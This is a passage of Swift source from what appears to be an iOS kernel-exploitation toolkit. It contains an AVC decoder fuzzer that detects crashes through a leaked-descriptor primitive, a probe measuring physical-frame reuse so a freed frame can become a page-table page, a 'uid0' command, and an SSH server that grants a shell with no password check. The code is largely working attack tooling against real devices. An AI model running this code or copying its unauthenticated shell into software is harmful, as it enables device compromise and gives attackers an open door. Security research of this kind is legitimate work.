    //     hardening and input validation are exactly what we are measuring.
    private struct AVCEntry {
        let name: String
        let data: [UInt8]
    }

    private static func avcNalType(_ u: [UInt8]) -> Int {
        u.isEmpty ? -1 : Int(u[0] & 0x1F)
    }

    private static func avcSplit(_ d: [UInt8]) -> [[UInt8]] {
        var units: [[UInt8]] = []
        var cur: [UInt8] = []
        var i = 0
        while i < d.count {
            if i + 3 < d.count, d[i] == 0, d[i + 1] == 0, d[i + 2] == 0, d[i + 3] == 1 {
                if !cur.isEmpty { units.append(cur) }
                cur = []; i += 4; continue
            }
            if i + 2 < d.count, d[i] == 0, d[i + 1] == 0, d[i + 2] == 1 {
                if !cur.isEmpty { units.append(cur) }
                cur = []; i += 3; continue
            }
            cur.append(d[i]); i += 1
        }
        if !cur.isEmpty { units.append(cur) }
        return units
    }

    /// first_mb_in_slice, after emulation-prevention removal.
    private static func avcFirstMB(_ nal: [UInt8]) -> Int? {
        guard nal.count > 1 else { return nil }
        var rb: [UInt8] = []
        var zeros = 0
        for j in 1..<nal.count {
            if zeros >= 2 && nal[j] == 3 { zeros = 0; continue }
            zeros = nal[j] == 0 ? zeros + 1 : 0
            rb.append(nal[j])
        }
        var bitIdx = 0
        func bit() -> Int? {
            guard bitIdx < rb.count * 8 else { return nil }
            let v = Int((rb[bitIdx >> 3] >> (7 - (bitIdx & 7))) & 1)
            bitIdx += 1
            return v
        }
        var z = 0
        while true {
            guard let b = bit() else { return nil }
            if b == 1 { break }
            z += 1
            if z > 31 { return nil }
        }
        if z == 0 { return 0 }
        var suffix = 0
        for _ in 0..<z {
            guard let b = bit() else { return nil }
            suffix = (suffix << 1) | b
        }
        return (1 << z) - 1 + suffix
    }

    /// Group NAL units into access units, mirroring lab/avcfuzz.py
    /// `access_units()` exactly. A new AU starts at a parameter set / SEI / AUD
    /// *only once the current AU already holds a slice*, or at a slice whose
    /// first_mb_in_slice == 0 once the current AU already holds a slice. Leading
    /// SPS/PPS/SEI therefore belong to the picture they introduce — that is the
    /// H.264 7.4.1.2.4 boundary rule, and it is what lets an entry carry a real
    /// decoder state transition (mid-stream SPS/PPS, or a spliced second
    /// picture) rather than a single-picture exercise.
    private static func avcAccessUnits(_ units: [[UInt8]]) -> [[[UInt8]]] {
        var aus: [[[UInt8]]] = []
        var cur: [[UInt8]] = []
        var haveSlice = false
        for u in units {
            let t = avcNalType(u)
            var starts = false
            if !cur.isEmpty && haveSlice {
                if t == 7 || t == 8 || t == 6 || t == 9 {
                    starts = true
                } else if t == 1 || t == 5, (avcFirstMB(u) ?? -1) == 0 {
                    starts = true
                }
            }
            if starts {
                aus.append(cur)
                cur = []
                haveSlice = false
            }
            cur.append(u)
            if t == 1 || t == 5 { haveSlice = true }
        }
        if !cur.isEmpty { aus.append(cur) }
        return aus
    }

    /// The corpus format written by lab/avcfuzz.py:
    ///   "AVCF" | u32 version | u32 count | { u16 nameLen | name | u32 len | data }
    private static func avcLoadCorpus(_ path: String) -> (entries: [AVCEntry], why: String) {
        guard let raw = FileManager.default.contents(atPath: path) else {
            return ([], "no such file: \(path)")
        }
        let b = [UInt8](raw)
        func u16(_ o: Int) -> Int { o + 1 < b.count ? (Int(b[o]) << 8 | Int(b[o + 1])) : -1 }
        func u32(_ o: Int) -> Int {
            guard o + 3 < b.count else { return -1 }
            return (Int(b[o]) << 24) | (Int(b[o + 1]) << 16) | (Int(b[o + 2]) << 8) | Int(b[o + 3])
        }
        guard b.count >= 12, b[0] == 0x41, b[1] == 0x56, b[2] == 0x43, b[3] == 0x46 else {
            return ([], "bad magic (not an AVCF corpus)")
        }
        let version = u32(4), count = u32(8)
        guard version == 1, count >= 0 else { return ([], "unsupported version \(version)") }
        var off = 12
        var entries: [AVCEntry] = []
        entries.reserveCapacity(count)
        for _ in 0..<count {
            let nl = u16(off); off += 2
            guard nl >= 0, off + nl <= b.count else { return (entries, "truncated name") }
            let name = String(decoding: b[off..<(off + nl)], as: UTF8.self); off += nl
            let dl = u32(off); off += 4
            guard dl >= 0, off + dl <= b.count else { return (entries, "truncated data") }
            entries.append(AVCEntry(name: name, data: Array(b[off..<(off + dl)])))
            off += dl
        }
        return (entries, "ok \(entries.count) entries, \(b.count) B")
    }

    /// CrashReporter contents via the daemon-vended descriptor. `.ips` only.
    private static func avcCrashSet() -> Set<String> {
        Set(CMFdLeak.enumerateNames(
            path: "/private/var/mobile/Library/Logs/CrashReporter", limit: 400)
            .filter { $0.hasSuffix(".ips") })
    }

    /// Collapse the `-YYYY-MM-DD-HHMMSS` + `-N` suffixes to a process name so a
    /// hit reads "mediaserverd" rather than five timestamps.
    private static func avcProcName(_ report: String) -> String {
        var base = report
        if base.hasSuffix(".ips") { base.removeLast(4) }
        let parts = base.split(separator: "-")
        if parts.count > 2 { return parts.dropLast(2).joined(separator: "-") }
        return base
    }

    private func cmdAVCFuzz(args: [String]) -> String {
        let corpusName = args.first ?? "corpus.bin"
        let start = args.count > 1 ? (Int(args[1]) ?? 0) : 0
        let count = args.count > 2 ? (Int(args[2]) ?? 0) : 0        // 0 = to the end
        let budget = args.count > 3 ? (Double(args[3]) ?? 90) : 90   // seconds
        let settle = args.count > 4 ? (Double(args[4]) ?? 0.35) : 0.35
        // arg 5: "hw" requires the hardware decoder. Without it VT may silently
        // fall back to a software decoder, and a bug there is a userspace escape
        // rather than a kernel-driver bug — the two are not the same target.
        let requireHW = args.count > 5 && args[5].lowercased() == "hw"

        let path = corpusName.hasPrefix("/") ? corpusName : (docDir + "/" + corpusName)
        let (all, why) = Self.avcLoadCorpus(path)
        var lines = ["avcfuzz — out-of-process AVC decode campaign",
                     "  corpus: \(path) — \(why)"]
        guard !all.isEmpty else { return lines.joined(separator: "\n") + "\n" }

        let lo = min(max(start, 0), all.count)
        let hi = count > 0 ? min(lo + count, all.count) : all.count
        guard lo < hi else {
            return lines.joined(separator: "\n") + "\n  nothing to do (lo=\(lo) hi=\(hi))\n"
        }
        let slice = Array(all[lo..<hi])

        // Oracle baseline. Zero reports means the vending primitive refused and
        // the run cannot attribute anything — say it, do not run blind.
        let before = Self.avcCrashSet()
        lines.append("  oracle baseline: \(before.count) .ips report(s) visible")
        if before.isEmpty {
            lines.append("  ⚠ ORACLE VOID: CrashReporter is not enumerable through the " +
                         "vended descriptor, so 'no hit' would be meaningless here")
        }
        lines.append("  entries [\(lo)..<\(hi)] of \(all.count), budget \(Int(budget))s, " +
                     "settle \(settle)s")

        let logPath = docDir + "/avcfuzz.log"
        func log(_ s: String) {
            let line = String(format: "%.3f %@\n", Date().timeIntervalSince1970, s)
            if let fh = FileHandle(forWritingAtPath: logPath) {
                defer { try? fh.close() }
                fh.seekToEndOfFile()
                fh.write(line.data(using: .utf8)!)
                fh.synchronizeFile()
            } else {
                try? line.write(toFile: logPath, atomically: true, encoding: .utf8)
            }
        }
        log("=== avcfuzz \(lo)..<\(hi) baseline=\(before.count) reports ===")

        let began = Date()
        var decoded = 0, timeouts = 0, consecTimeouts = 0
        var hwDecodes = 0, swDecodes = 0
        var statusHist: [Int32: Int] = [:]
        var newReports: [String] = []
        var hitEntry: String? = nil
        var oracleChecked = 0

        for (idx, e) in slice.enumerated() {
            if Date().timeIntervalSince(began) > budget { break }

            let units = Self.avcSplit(e.data)
            // Format description from the FIRST SPS + FIRST PPS. A mid-stream
            // parameter set (the spsmid.* class) is deliberately NOT folded in
            // here — it must travel in-band with its picture, which is the state
            // transition under test.
            guard let spsNal = units.first(where: { Self.avcNalType($0) == 7 }),
                  let ppsNal = units.first(where: { Self.avcNalType($0) == 8 }) else {
                log("#\(lo + idx) \(e.name): no SPS/PPS — skipped")
                continue
            }
            var psBlob = Data()
            var offsets: [(Int, Int)] = []
            for u in [spsNal, ppsNal] {
                offsets.append((psBlob.count, u.count))
                psBlob.append(contentsOf: u)
            }
            var fmt: CMFormatDescription?
            let st1 = psBlob.withUnsafeBytes { raw -> OSStatus in
                guard let base = raw.bindMemory(to: UInt8.self).baseAddress else { return -1 }
                var ptrs = offsets.map { base + $0.0 }
                var sizes = offsets.map { $0.1 }
                return CMVideoFormatDescriptionCreateFromH264ParameterSets(
                    allocator: kCFAllocatorDefault, parameterSetCount: ptrs.count,
                    parameterSetPointers: &ptrs, parameterSetSizes: &sizes,
                    nalUnitHeaderLength: 4, formatDescriptionOut: &fmt)
            }
            guard st1 == noErr, let fmt = fmt else {
                log("#\(lo + idx) \(e.name): format desc failed \(st1)")
                continue
            }

            // Fresh session per entry: a decoder left in a bad state by entry
            // N must not decide entry N+1.
            var session: VTDecompressionSession?
            let attrs: [String: Any] = [
                kCVPixelBufferPixelFormatTypeKey as String:
                    kCVPixelFormatType_420YpCbCr8BiPlanarVideoRange,
            ]
            let st2 = VTDecompressionSessionCreate(
                allocator: kCFAllocatorDefault, formatDescription: fmt,
                decoderSpecification: requireHW
                    ? [kVTVideoDecoderSpecification_RequireHardwareAcceleratedVideoDecoder
                        as String: true] as CFDictionary
                    : nil,
                imageBufferAttributes: attrs as CFDictionary,
                outputCallback: nil, decompressionSessionOut: &session)
            guard st2 == noErr, let session = session else {
                log("#\(lo + idx) \(e.name): session create \(st2)")
                continue
            }
            // Which decoder actually ran? A software fallback is out-of-process
            // but NOT the kernel AVD driver, so the target differs materially.
            var hwRef: CFTypeRef?
            if VTSessionCopyProperty(
                session,
                key: kVTDecompressionPropertyKey_UsingHardwareAcceleratedVideoDecoder,
                allocator: kCFAllocatorDefault, valueOut: &hwRef) == noErr,
               let isHW = hwRef as? Bool {
                if isHW { hwDecodes += 1 } else { swDecodes += 1 }
            }

            // Split into access units (mirrors lab/avcfuzz.py access_units()).
            // The 2-AU corpus classes (xsp.* splice, spsmid.* mid-stream
            // parameter set) only exist as a decoder state transition, so a
            // single-sample runner would silently truncate every one of them to
            // AU1 and measure nothing. Cap at 8 AUs so one pathological entry
            // cannot stall the batch.
            let aus = Array(Self.avcAccessUnits(units).prefix(8))

            // One local decode of one length-prefixed AVCC sample. Returns
            // (status, frameCount); -900 marks a timeout and never counts as a
            // hit on its own.
            func decodeSample(_ sample: Data) -> (OSStatus, Int) {
                var bb: CMBlockBuffer?
                let st3 = sample.withUnsafeBytes { raw -> OSStatus in
                    guard let base = raw.baseAddress else { return -1 }
                    let r = CMBlockBufferCreateWithMemoryBlock(
                        allocator: kCFAllocatorDefault, memoryBlock: nil,
                        blockLength: sample.count, blockAllocator: kCFAllocatorDefault,
                        customBlockSource: nil, offsetToData: 0, dataLength: sample.count,
                        flags: 0, blockBufferOut: &bb)
                    guard r == noErr, let bb = bb else { return r }
                    return CMBlockBufferReplaceDataBytes(with: base, blockBuffer: bb,
                                                         offsetIntoDestination: 0,
                                                         dataLength: sample.count)
                }
                guard st3 == noErr, let bb = bb else { return (st3, 0) }
                var sb: CMSampleBuffer?
                var timing = CMSampleTimingInfo(duration: CMTime(value: 1, timescale: 30),
                                                presentationTimeStamp: .zero,
                                                decodeTimeStamp: .invalid)
                let st4 = CMSampleBufferCreateReady(
                    allocator: kCFAllocatorDefault, dataBuffer: bb, formatDescription: fmt,
                    sampleCount: 1, sampleTimingEntryCount: 1, sampleTimingArray: &timing,
                    sampleSizeEntryCount: 0, sampleSizeArray: nil, sampleBufferOut: &sb)
                guard st4 == noErr, let sb = sb else { return (st4, 0) }
                let sem = DispatchSemaphore(value: 0)
                var s: OSStatus = -1
                var n = 0
                let handler: VTDecompressionOutputHandler = { st, _, _, _, _ in
                    s = st
                    if st == noErr { n += 1 }
                    sem.signal()
                }
                let st5 = VTDecompressionSessionDecodeFrame(
                    session, sampleBuffer: sb, flags: [], infoFlagsOut: nil,
                    outputHandler: handler)
                if st5 != noErr { return (st5, 0) }
                guard sem.wait(timeout: .now() + 3.5) == .success else { return (-900, 0) }
                return (s, n)
            }

            var status: OSStatus = -998   // no AU carried a slice => not attempted
            var frames = 0
            var sliceCount = 0
            var ausDecoded = 0
            for au in aus {
                let auSlices = au.filter {
                    let t = Self.avcNalType($0); return t == 1 || t == 5
                }
                guard !auSlices.isEmpty else { continue }
                sliceCount += auSlices.count
                // Frame ALL NALs of the AU into one sample: an in-band SPS/PPS
                // must travel with its picture, not be silently dropped.
                var sample = Data()
                for u in au {
                    var n = UInt32(u.count).bigEndian
                    withUnsafeBytes(of: &n) { sample.append(contentsOf: $0) }
                    sample.append(contentsOf: u)
                }
                let (s, n) = decodeSample(sample)
                ausDecoded += 1
                if s == -900 { timeouts += 1; consecTimeouts += 1 } else { consecTimeouts = 0 }
                if s != noErr { status = s; break }
                status = s
                frames += n
            }
            VTDecompressionSessionWaitForAsynchronousFrames(session)
            VTDecompressionSessionInvalidate(session)
            if ausDecoded == 0 {
                log("#\(lo + idx) \(e.name): no slices in any AU — skipped")
                continue
            }
            decoded += 1
            statusHist[status, default: 0] += 1
            log(String(format: "#%d %@ status=%d frames=%d slices=%d aus=%d",
                       lo + idx, e.name, status, frames, sliceCount, ausDecoded))

            // Oracle: every 16 entries and whenever the decode path looks
            // unhealthy. On a hit, bisect this run by reporting the exact
            // entry that was live when the report appeared.
            if decoded % 16 == 0 || consecTimeouts >= 3 || Date().timeIntervalSince(began) > budget {
                Thread.sleep(forTimeInterval: settle)
                let now = Self.avcCrashSet()
                oracleChecked += 1
                let fresh = now.subtracting(before)
                if !fresh.isEmpty {
                    newReports = Array(fresh)
                    hitEntry = e.name
                    log("HIT near #\(lo + idx) \(e.name): \(fresh.count) new report(s): " +
                        fresh.sorted().prefix(3).joined(separator: ","))
                    break
                }
                if consecTimeouts >= 5 {
                    log("consecutive timeouts >= 5 — decoder path wedged, stopping")
                    break
                }
            }
        }

        // Final settle so a report written a moment after the last decode is
        // still attributed to this batch rather than the next one.
        if newReports.isEmpty {
            Thread.sleep(forTimeInterval: max(settle, 1.0))
            let now = Self.avcCrashSet()
            let fresh = now.subtracting(before)
            if !fresh.isEmpty { newReports = Array(fresh); hitEntry = "(after last entry)" }
        }

        let elapsed = Date().timeIntervalSince(began)
        let hist = statusHist.map { "\($0.key):\($0.value)" }.sorted().joined(separator: " ")
        lines.append(String(format: "  ran %d entry(ies) in %.1fs — decoded=%d timeouts=%d",
                            hi - lo, elapsed, decoded, timeouts))
        lines.append("  status histogram: [\(hist)]")
        lines.append("  decoder actually used: hardware=\(hwDecodes) software=\(swDecodes)" +
                     (requireHW ? " (hardware REQUIRED)" : " (no hardware requirement)"))
        lines.append("  oracle checks: \(oracleChecked)")

        if newReports.isEmpty {
            let procs = Self.avcCrashSet().subtracting(before)
            _ = procs
            lines.append("  VERDICT: no new crash report — decoder survived this batch")
            lines.append("  (a silence is a weak negative: it measures the decoder's " +
                         "validation, not our imagination)")
            log("VERDICT: clean batch \(lo)..<\(hi) decoded=\(decoded) timeouts=\(timeouts)")
        } else {
            let procs = Set(newReports.map { Self.avcProcName($0) })
            lines.append("  VERDICT: OUT-OF-PROCESS HIT — \(newReports.count) new report(s) " +
                         "while our image list was unchanged")
            lines.append("  crashed process(es): " + procs.sorted().joined(separator: ", "))
            lines.append("  culprit entry: \(hitEntry ?? "?")")
            for r in newReports.sorted().prefix(6) { lines.append("    NEW: \(r)") }
            lines.append("  next: replay \(hitEntry ?? "the named mutant") with " +
                         "`vtprobe-ext` to confirm, then diff its single field " +
                         "against the base")
            log("VERDICT: HIT \(newReports.count) reports near \(hitEntry ?? "?") " +
                "procs=\(procs.sorted().joined(separator: ","))")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - tracetail command
    // The race trace is the crash-surviving record (fsynced per line), and a
    // full `cat` over the channel gets truncated on long sessions. This prints
    // only the tail, which is what post-crash inspection needs.
    private func cmdTraceTail(args: [String]) -> String {
        let n = args.first.flatMap { Int($0) } ?? 30
        guard let text = try? String(contentsOfFile: RaceTrace.path(), encoding: .utf8) else {
            return "tracetail: no trace at \(RaceTrace.path())\n"
        }
        let lines = text.split(separator: "\n", omittingEmptySubsequences: false)
        return "tracetail — last \(min(n, lines.count)) of \(lines.count) line(s) in " +
               "\(RaceTrace.path())\n" +
               lines.suffix(n).joined(separator: "\n") + "\n"
    }

    // MARK: - reuseprobe command (§4B recycling-depth measurement)
    // The §4B condition needs a released frame to be RE-DRAWN by the allocator
    // and become a page-table page before the device fires. Whether that is
    // even reachable depends on where a freed frame sits in the free list:
    // hand it out immediately and the existing design is nearly right; hand it
    // out only after tens of thousands of allocations and no amount of spraying
    // at the old width will ever reach it.
    //
    // This measures the depth directly. Release N canary-filled frames, then
    // fault in pages one at a time and look for the canary in each: the first
    // index at which it appears is the recycling depth for that width.
    //
    // reuseprobe [FREE_PAGES] [SCAN_PAGES]
    private func cmdReuseProbe(args: [String]) -> String {
        let page = Int(vm_page_size)
        let freePages = args.first.flatMap { Int($0) } ?? 16
        let scanPages = args.dropFirst().first.flatMap { Int($0) } ?? 16384
        var lines = ["reuseprobe — §4B recycling depth " +
                     "(released=\(freePages) frame(s), scan=\(scanPages) frame(s))"]
        guard freePages > 0, scanPages > 0 else {
            return lines.joined(separator: "\n") + "\n  bad args\n"
        }
        var needle = [UInt8](Core.canaryPrefix)      // 12 bytes
        needle += [0x52, 0x50, UInt8(freePages & 0xFF), 0x00]
        let freeBytes = freePages * page
        guard let src = mmap(nil, freeBytes, PROT_READ | PROT_WRITE,
                             MAP_ANON | MAP_PRIVATE, -1, 0),
              Int(bitPattern: src) != -1 else {
            return lines.joined(separator: "\n") + "\n  candidate mmap failed\n"
        }
        let blocks = freeBytes / needle.count
        var fill = [UInt8]()
        fill.reserveCapacity(blocks * needle.count)
        for _ in 0..<blocks { fill += needle }
        fill.withUnsafeBytes { _ = memcpy(src, $0.baseAddress!, fill.count) }
        munmap(src, freeBytes)
        lines.append("  released \(freeBytes / 1024) KB of canary-filled frames " +
                     "(\(blocks) copy of the needle per frame)")

        let scanBytes = scanPages * page
        guard let dst = mmap(nil, scanBytes, PROT_READ | PROT_WRITE,
                             MAP_ANON | MAP_PRIVATE | MAP_NORESERVE, -1, 0),
              Int(bitPattern: dst) != -1 else {
            return lines.joined(separator: "\n") + "\n  scan mmap failed (errno \(errno))\n"
        }
        defer { munmap(dst, scanBytes) }

        var firstHit = -1
        var hits = 0
        var touched = 0
        let tallies = 8
        var perSlab = [Int](repeating: 0, count: tallies)
        let slab = max(scanPages / tallies, 1)
        needle.withUnsafeBytes { nb in
            for i in 0..<scanPages {
                let p = dst + i * page
                memset(p, 0x11, 1)          // fault this page in → a frame is drawn
                touched += 1
                if memmem(p, page, nb.baseAddress!, needle.count) != nil {
                    if firstHit < 0 { firstHit = i }
                    hits += 1
                    perSlab[min(i / slab, tallies - 1)] += 1
                }
            }
        }
        lines.append("  scanned \(touched) freshly faulted frame(s) = " +
                     "\(touched * page / 1024) KB consumed")
        if firstHit >= 0 {
            lines.append("  FIRST recycled at allocation index \(firstHit) " +
                         "(≈\(firstHit * page / 1024) KB of allocations)")
            lines.append("  total recycled frames: \(hits)/\(touched)")
            lines.append("  distribution by slab: " +
                         perSlab.map(String.init).joined(separator: "/"))
            lines.append("  → depth \(firstHit): the churn must consume at least " +
                         "that many frames before our frame is drawn")
        } else {
            lines.append("  canary NOT seen within \(touched) faulted frame(s) — " +
                         "INCONCLUSIVE, not a negative:")
            lines.append("  XNU zero-fills anonymous pages when it hands a frame to a new anon")
            lines.append("  mapping, so a reused frame reads as ZERO and the canary cannot")
            lines.append("  survive the reuse this probe is looking for. A canary hit therefore")
            lines.append("  proves reuse, but a miss proves nothing about depth.")
            lines.append("  SOUND reuse signal for anon frames: STRUCTURED (PTE-shaped, non-zero)")
            lines.append("  content, since page-table pages are not zero-filled — which is what")
            lines.append("  the campaign's per-page §4D scan measures, not this command.")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - selftest (in-app console bridge health check)
    //
    // Every case below is routed through `consoleOutput(_:)` — the exact entry
    // point the app's Console tab uses — so a passing run proves the bridge
    // works for each command, not merely that the command exists. Only
    // read-only or explicitly bounded diagnostics are included: nothing here
    // can panic the device, mutate kernel state, or leave anything behind, so
    // it is safe to fire from a button or from CI.
    private func cmdSelfTest() -> String {
        struct Case {
            let name: String
            let cmd: String
            let want: String     // "" = non-empty output is enough
        }
        let cases: [Case] = [
            Case(name: "help",       cmd: "help",                 want: "built-in commands"),
            Case(name: "id",         cmd: "id",                   want: "uid="),
            Case(name: "uid0",       cmd: "uid0",                 want: "uid"),
            Case(name: "uname",      cmd: "uname -a",             want: "Darwin"),
            Case(name: "pwd",        cmd: "pwd",                  want: ""),
            Case(name: "ls",         cmd: "ls",                   want: ""),
            Case(name: "ent",        cmd: "ent",                  want: ""),
            Case(name: "ps",         cmd: "ps",                   want: ""),
            Case(name: "sysctl",     cmd: "sysctl kern.osversion", want: ""),
            Case(name: "probe",      cmd: "probe",                want: ""),
            Case(name: "jpeg",       cmd: "jpeg",                 want: "IOServiceOpen"),
            Case(name: "madvprobe",  cmd: "madvprobe 32",         want: "DONTNEED"),
            Case(name: "reuseprobe", cmd: "reuseprobe 2 256",     want: "scanned"),
            Case(name: "tracetail",  cmd: "tracetail 3",          want: ""),
        ]
        var lines = ["selftest — in-app console bridge, \(cases.count) case(s)"]
        var passed = 0
        var failures: [String] = []
        for c in cases {
            let out = consoleOutput(c.cmd)
            let ok = !out.isEmpty && (c.want.isEmpty || out.contains(c.want))
            if ok {
                passed += 1
            } else {
                let head = out.split(separator: "\n").first.map(String.init) ?? "(no output)"
                failures.append("\(c.name): \(head)")
            }
            let pad = String(repeating: " ", count: max(0, 10 - c.name.count))
            lines.append("  \(ok ? "PASS" : "FAIL")  \(c.name)\(pad) \(out.count) byte(s)")
        }
        lines.append("  \(passed)/\(cases.count) passed — bridge " +
                     (passed == cases.count ? "OK" : "DEGRADED"))
        for f in failures { lines.append("    ↳ \(f)") }
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdSysctl(args: [String]) -> String {
        guard let name = args.first else { return "sysctl: missing name\n" }
        var size = 0
        guard sysctlbyname(name, nil, &size, nil, 0) == 0, size > 0 else {
            return "sysctl: \(name): unknown oid (errno \(errno))\n"
        }
        var buf = [UInt8](repeating: 0, count: size)
        guard sysctlbyname(name, &buf, &size, nil, 0) == 0 else {
            return "sysctl: \(name): read failed (errno \(errno))\n"
        }
        let bytes = buf.prefix(size).filter { $0 != 0 }
        if bytes.allSatisfy({ $0 >= 0x20 && $0 < 0x7F }) {
            return "\(name): \(String(decoding: bytes, as: UTF8.self))\n"
        }
        if bytes.count <= 8 {
            var v: UInt64 = 0
            withUnsafeMutableBytes(of: &v) { dst in
                bytes.withUnsafeBufferPointer { src in
                    dst.copyMemory(from: UnsafeRawBufferPointer(src))
                }
            }
            return "\(name): \(v)\n"
        }
        return name + ": " + cstr(buf) + "\n"
    }

    // MARK: small helpers

    private func resolve(_ path: String) -> String {
        if path.hasPrefix("/") { return path }
        return cwd + "/" + path
    }

    private func pwName(_ uid: uid_t) -> String {
        guard let pw = getpwuid(uid), let n = pw.pointee.pw_name else { return String(uid) }
        return String(cString: n)
    }

    private func pwDir() -> String {
        if let pw = getpwuid(getuid()), let d = pw.pointee.pw_dir {
            return String(cString: d)
        }
        return cwd
    }

    private func grName(_ gid: gid_t) -> String {
        guard let gr = getgrgid(gid), let n = gr.pointee.gr_name else { return String(gid) }
        return String(cString: n)
    }

    /// C string out of a fixed char array / tuple, NUL-terminated or not.
    private func cstr<T>(_ value: T) -> String {
        var v = value
        return withUnsafeBytes(of: &v) { raw in
            var bytes: [CChar] = []
            for b in raw {
                if b == 0 { break }
                bytes.append(CChar(bitPattern: b))
            }
            bytes.append(0)
            return String(cString: bytes)
        }
    }

    private func tokenize(_ s: String) -> [String] {
        var toks: [String] = []
        var cur = ""
        var inQuote = false
        for ch in s {
            switch ch {
            case "\"":
                inQuote.toggle()
            case " ", "\t", "\r":
                if !inQuote {
                    if !cur.isEmpty { toks.append(cur); cur = "" }
                } else {
                    cur.append(ch)
                }
            default:
                cur.append(ch)
            }
        }
        if !cur.isEmpty { toks.append(cur) }
        return toks
    }
}

// MARK: - SSH session (one connection)

/// Drives one SSH connection through version exchange, KEX, userauth and
/// a single session channel. All state lives on `queue`.
private final class SSHSession: Identifiable {
    enum Phase {
        case versionExchange
        case inBand   // plaintext binary packets
        case encrypted   // after NEWKEYS
    }

    let id = UUID()
    private let conn: NWConnection
    private let queue: DispatchQueue
    private let log: (String) -> Void
    private var phase: Phase = .versionExchange
    private var buffer = Data()

    // KEX state
    private let hostSigningKey = Curve25519.Signing.PrivateKey()
    private var clientVersion: String = ""
    private var kexInitClient = Data()   // I_C: client KEXINIT payload (incl. msg byte)
    private var kexInitServer = Data()   // I_S: server KEXINIT payload (incl. msg byte)
    private var discardGuessedPacket = false
    private var seqSend: UInt64 = 0
    private var seqRecv: UInt64 = 0
    private var sendKey1 = Data()   // encrypts our payload (AEAD)
    private var sendKey2 = Data()   // encrypts our length field + keys tag
    private var recvKey1 = Data()   // decrypts client payload (AEAD)
    private var recvKey2 = Data()   // decrypts client length field + tag

    // Channel state (single session channel)
    private var clientChannel: UInt32 = 0
    private var channelOpen = false
    private var channelClosed = false
    private var sendWindow = 0
    private var outgoing = Data()
    private var shell: ShellLike?
    private var pendingInput = Data()
    private var closed = false

    var onEnd:  ((UUID) -> Void)?
    var onHit:  ((Int) -> Void)?
    var onRoot: (() -> Void)?

    init(conn: NWConnection, clientVersion: String,
         log: @escaping (String) -> Void) {
        self.conn = conn
        self.clientVersion = clientVersion
        self.log = log
        self.queue = DispatchQueue(label: "spby.ssh.session.\(id.uuidString)")
    }

    func cancel() { cleanup() }

    func start() {
        log("session: start() entered")
        conn.stateUpdateHandler = { [weak self] state in
            guard let self = self else { return }
            if case .failed = state { self.cleanup() }
            if case .cancelled = state { self.cleanup() }
        }
        conn.start(queue: queue)
        conn.send(content: Data(SSH.version.utf8) + Data([0x0D, 0x0A]),
                  completion: .contentProcessed { _ in })
        receive()
    }

    // MARK: receive / parse

    private func receive() {
        conn.receive(minimumIncompleteLength: 1, maximumLength: 65536) {
            [weak self] data, _, _, error in
            guard let self = self else { return }
            if let d = data, !d.isEmpty { self.buffer.append(d) }
            if error != nil { self.cleanup(); return }
            if !self.parse() { return }   // fatal — cleanup() already ran
            self.receive()
        }
    }

    private func parse() -> Bool {
        while true {
            switch phase {
            case .versionExchange:
                guard let idx = buffer.firstIndex(of: UInt8(ascii: "\n")) else {
                    return buffer.count < 4096
                }
                let line = String(decoding: buffer[..<idx], as: UTF8.self)
                buffer.removeFirst(idx + 1)
                let trimmed = line.trimmingCharacters(in: .whitespacesAndNewlines)
                guard trimmed.hasPrefix("SSH-") else { continue }   // junk line
                guard trimmed.hasPrefix("SSH-2") else {
                    log("client version \(trimmed) not SSH-2 — closing")
                    return false
                }
                clientVersion = trimmed
                phase = .inBand
                continue

            case .inBand:
                guard buffer.count >= 4 else { return true }
                var length: UInt32 = 0
                for b in buffer.prefix(4) { length = (length << 8) | UInt32(b) }
                guard length >= 12, length <= SSH.maxPacketLength else {
                    log("bad plaintext packet length \(length) — closing")
                    return false
                }
                guard buffer.count - 4 >= Int(length) else { return true }
                // NB: Data's startIndex advances after removeFirst on Darwin
                let start = buffer.startIndex
                let rest = buffer.subdata(in: (start + 4)..<(start + 4 + Int(length)))
                buffer.removeFirst(4 + Int(length))
                seqRecv &+= 1
                guard let payload = unpack(rest) else { return false }
                if !handle(payload) { return false }
                continue

            case .encrypted:
                guard buffer.count >= 4 else { return true }
                guard let length = decryptLength(Data(buffer.prefix(4))) else {
                    log("could not decrypt packet length — closing")
                    return false
                }
                guard length >= 12, length <= SSH.maxPacketLength else {
                    log("bad encrypted packet length \(length) — closing")
                    return false
                }
                guard buffer.count - 4 >= Int(length) else { return true }
                let lenCt = Data(buffer.prefix(4))
                let start = buffer.startIndex
                // chachapoly wire packet = lenCt(4) + ct(length) + tag(16);
                // decryptPayload wants ciphertext AND tag, so take length+16.
                guard buffer.count - 4 >= Int(length) + 16 else { return true }
                let rest = buffer.subdata(in: (start + 4)..<(start + 4 + Int(length) + 16))
                buffer.removeFirst(4 + Int(length) + 16)
                guard let plaintext = decryptPayload(rest, lenCt: lenCt),
                      let payload = unpack(plaintext) else { return false }
                seqRecv &+= 1
                if !handle(payload) { return false }
                continue
            }
        }
    }

    /// Strip the padding-length byte and trailing padding.
    private func unpack(_ rest: Data) -> Data? {
        guard rest.count > 1 else { return nil }
        let padLen = Int(rest[rest.startIndex])
        guard padLen >= 4, rest.count > padLen else { return nil }
        return rest.dropFirst().prefix(rest.count - 1 - padLen)
    }

    // MARK: message handling

    private func handle(_ payload: Data) -> Bool {
        var p = SSHBuffer(payload)
        do {
            log("recv msg \(payload.first.map(Int.init) ?? -1)")
            switch Int(try p.u8()) {
            case SSH.disconnect:
                cleanup()
                return false

            case SSH.ignore, SSH.unimplemented, SSH.debugMsg, SSH.extInfo:
                return true

            case SSH.serviceRequest:
                let service = try p.text()
                var reply = SSHPacket()
                reply.u8(UInt8(SSH.serviceAccept))
                reply.str(service)
                send(reply.data)
                return true

            case SSH.userauthRequest:
                _ = try p.text()                       // user name
                _ = try p.text()                       // service name
                let method = try p.text()
                // Honest debug auth: accept "none" and "password" without
                // verification (the banner says so); anything else fails.
                if method == "none" || method == "password" {
                    // Banner must arrive BEFORE success: once the client sees
                    // SUCCESS it switches to the connection-protocol dispatch
                    // table and no longer handles USERAUTH_BANNER (53).
                    sendBanner()
                    send(Data([UInt8(SSH.userauthSuccess)]))
                } else {
                    var fail = SSHPacket()
                    fail.u8(UInt8(SSH.userauthFailure))
                    fail.str(Data("none,password".utf8))
                    fail.u8(0)
                    send(fail.data)
                }
                return true

            case SSH.kexInit:
                return handleKexInit(payload)

            case SSH.kexdhInit:
                return handleKexdhInit(payload)

            case SSH.newKeys:
